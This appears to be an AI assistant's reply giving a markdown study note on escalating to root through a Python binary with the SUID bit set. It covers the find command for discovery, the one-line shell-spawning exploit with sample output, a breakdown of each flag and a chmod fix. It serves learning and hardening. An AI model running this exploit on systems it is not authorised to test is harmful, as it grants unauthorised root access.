Here is the full file in the exact same format as your other SUID writeups. Save it as python.md inside all_suid_privescs/:

```markdown
# SUID PrivEsc: python

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep python
```

Expected output:

```text
/usr/bin/python
```

# 2. Exploitation

the exploit/abuse command:

```bash
python -c "import os; os.system('/bin/bash -p')"
```

command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:

```bash
normalwww-datashell:/$ python -c "import os; os.system('/bin/bash -p')"      <-- shell change

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works

Breaking down the command: python -c "import os; os.system('/bin/bash -p')"

· python -> Executes the Python interpreter. Because the binary has the SUID bit set, it starts with root privileges (EUID=0).
· -c -> Tells Python to execute the inline code string that follows instead of opening a script file.
· import os -> Imports the built-in OS module, giving Python access to system-level functions.
· os.system('/bin/bash -p') -> Spawns a new Bash shell as a child process. Because the parent python process is running as root (via SUID), the shell inherits those privileges.
· -p -> The most important flag. It tells /bin/bash to preserve the elevated privileges (EUID=0) instead of dropping them back to the normal user. (Note: using sudo isn't even needed since the SUID bit on python already provides root execution; if a specific box config allows sudo for a non-SUID setup, the same payload applies).

# 4. Mitigation (How to fix it)

Remove the SUID bit:

```bash
chmod u-s /usr/bin/python
```